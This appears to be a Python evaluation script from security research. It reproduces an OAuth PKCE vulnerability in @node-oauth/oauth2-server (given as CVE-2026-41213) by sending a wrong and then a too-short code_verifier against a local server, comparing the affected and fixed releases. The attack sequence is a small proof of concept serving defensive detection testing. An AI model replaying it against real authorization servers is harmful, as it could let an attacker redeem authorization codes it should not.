"""IdP-side CVE of @node-oauth/oauth2-server (PREDICTIONS-IDP.md, I5), with servers/node_oauth2_server.js (the library
wrapped in Express as its documentation shows) on the affected and the fixed release:
- I5 CVE-2026-41213 (GHSA-jhm7-29pj-4xvf; 5.2.1 / 5.3.0): the AS does not enforce the code_verifier syntax of RFC 7636
  and does not consume the code after a failed verifier check. Attack: authorization request with code_challenge =
  S256 of a 3-character verifier, one token request with a wrong verifier, then one with the short correct verifier.
  Predicted: I7 (M12) on the affected release only.
Conforming scenario: code flow with S256 PKCE and a 43-character verifier, one token request.
The browser is logged in (the library has no login page; the authenticateHandler returns the test user).
Usage: MSC_DEV=1 JAR=<v3 jar> UA_PORT=8101 CLIENT_PORT=8102 python3 evaluation/node_oauth2_server_eval.py [--smoke]"""
import base64, hashlib, os, subprocess, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import idp_runner as R
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..')); import msc_test_env as T   # MSC_TEST_PASSWORD, MSC_TEST_SECRET

PORT = 5130; AS = f'localhost:{PORT}'; BASE = f'http://{AS}'
CLIENT_HOST = 'localhost:5131'; REDIRECT = f'http://{CLIENT_HOST}/cb'
CLIENT_ID, CLIENT_SECRET = 'msc-idp-client', T.secret()
NODE = os.environ.get('NODE', os.path.expanduser('~/.nvm/versions/node/v22.20.0/bin/node'))
SLUG = 'node-oauth2-server-41213'
RELEASES = ['5.2.1', '5.3.0']
LONG_VERIFIER = 'dBjftJeZ4CVP-mJ92K9XxwKeGF3J1Y0trtWVFVp4UOM'          # 43 characters (RFC 7636, Appendix B)
SHORT_VERIFIER, WRONG_VERIFIER = 'abc', 'xyz'


def s256(v):
    return base64.urlsafe_b64encode(hashlib.sha256(v.encode()).digest()).rstrip(b'=').decode()


def start(rel):
    def f(d):
        R.kill_port(PORT)
        env = dict(os.environ, PORT=str(PORT), REDIRECT_URIS=REDIRECT, CLIENT_ID=CLIENT_ID, CLIENT_SECRET=CLIENT_SECRET,
                   NODE_PATH=os.path.join(R.ROOT, '.deps', f'oauth2-server-{rel}', 'node_modules'))
        return subprocess.Popen([NODE, 'node_oauth2_server.js'], cwd=os.path.join(R.ROOT, 'servers'), env=env,
                                stdout=open(os.path.join(d, 'server.log'), 'w'), stderr=subprocess.STDOUT)
    return f


def scenario(sc):
    def f():
        b = R.browser(); b._own = {AS}
        verifier = LONG_VERIFIER if sc == 'conforming' else SHORT_VERIFIER
        q = {'response_type': 'code', 'client_id': CLIENT_ID, 'redirect_uri': REDIRECT, 'state': f's-{sc}', 'scope': 'read',
             'code_challenge': s256(verifier), 'code_challenge_method': 'S256'}
        hops = R.follow(b, BASE + '/authorize?' + R.urllib.parse.urlencode(q), {CLIENT_HOST})
        loc = hops[-1][2] or ''
        code = R.urllib.parse.parse_qs(R.urllib.parse.urlsplit(loc).query).get('code', [None])[0]
        if not code: return {'hops': hops, 'summary': f'no code ({hops[-1][0]})'}
        c = R.client_session()
        attempts = [verifier] if sc == 'conforming' else [WRONG_VERIFIER, SHORT_VERIFIER]
        res = []
        for v in attempts:
            r = c.post(BASE + '/token', data={'grant_type': 'authorization_code', 'code': code, 'redirect_uri': REDIRECT,
                                              'code_verifier': v}, auth=(CLIENT_ID, CLIENT_SECRET), timeout=30)
            j = r.json() if r.headers.get('Content-Type', '').startswith('application/json') else {}
            res.append((len(v), r.status_code, 'access_token' if 'access_token' in j else j.get('error', '')))
        summ = '; '.join(f'verifier[{n}] -> {st} {what}' for n, st, what in res)
        return {'hops': hops, 'token_requests': res, 'summary': summ}
    return f


if __name__ == '__main__':
    reps = 1 if '--smoke' in sys.argv else R.REPS
    names = []
    labels = [{'label': 'AuthRequest', 'generic': 'Request', 'path': '/authorize'},
              {'label': 'TokenRequest', 'generic': 'Request', 'path': '/token', 'mandatoryParams': ['grant_type', 'code']},
              {'label': 'TokenResponse', 'generic': 'Response', 'path': '/token', 'mandatoryParams': ['access_token']}]
    cfg = R.logger_config(SLUG, AS, {'/authorize': ['GET', 'POST'], '/token': ['POST']}, CLIENT_HOST, {'/cb': ['GET']}, labels)
    for rel in RELEASES:
        for sc in ('conforming', 'attack'):
            for k in range(1, reps + 1):
                R.run(f'{SLUG}-{rel}-{sc}-{k}', cfg, start(rel), BASE + '/', scenario(sc), names)
    m = R.model(SLUG, 'reference-oidc-idp-code.json', {'C1': [REDIRECT], 'I1': [REDIRECT]})
    R.summarize(SLUG, RELEASES, ['conforming', 'attack'], m, 'I7', 'attack', names)
